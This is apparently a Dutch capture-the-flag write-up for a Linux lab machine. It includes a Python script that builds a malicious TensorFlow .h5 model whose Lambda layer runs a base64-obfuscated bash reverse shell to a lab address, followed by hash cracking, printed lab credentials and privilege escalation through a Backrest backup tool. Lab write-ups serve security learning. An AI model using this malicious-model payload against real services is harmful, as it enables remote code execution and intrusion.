#import "/template.typ": article

#document(
  "/writeups/artificial.html",
  title: "Artifical",
  date: datetime(year: 2025, month: 8, day: 30),
  keywords: ("linux", "easy"),
)[
  #show: article

  Op de webpagina is een manier om h5 models die gemaakt worden door TensorFlow
  te laden. Nu kun je in TensorFlow ook een lambda laag toevoegen die gewoon
  code uitvoert. Hiermee kan ik dus een "evil-h5" model maken om code executie
  te krijgen.

  ```python
  import tensorflow as tf

  def exploit(x):
      import os
      os.system('bash -c "$(echo -n YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNi4xMi85MDAxIDA+JjE= | base64 -d)"')
      return x

  model = tf.keras.Sequential()
  model.add(tf.keras.layers.Input(shape=(64,)))
  model.add(tf.keras.layers.Lambda(exploit))
  model.compile()
  model.save("exploit.h5")
  ```

  Hiermee hebben ik een revshell te pakken. Natuurlijk is hier een `users.db`
  met daarin een meerdere users en password hashes, deze lokaal gekopieerd en in
  hashcat gegooid en hiermee heb ik een hit.

  ```
  gael:c99175974b6e192936d97224638a34f8:mattp005numbertwo
  ```

  Met testen lijken deze credentials ook voor SSH te werken en hiermee dus een
  foothold op de server te pakken.

  = Privesc

  Op de server zie ik met `netstat -tunlp` dat er een backrest server draait,
  dit is een tool voor het maken van backups. Deze draait in `/opt/backrest` en
  daarnaast is er in `/var/backups` een user-readable backup hiervan.

  De config uit de backup geeft een wachtwoord hash (`base64` encoded `bcrypt`)
  en wanneer ik deze met hashcat kraak krijg ik:

  ```
  backrest_root:2d852d12f49b699238b025c1f11dbb54
  ```

  Dit geeft ook gelijk toegang tot de UI van backrest. In backrest zelf kan ik
  een backup maken van de root folder en met de integrated terminal die daar
  aanwezig is ook de flag uitlezen.
]
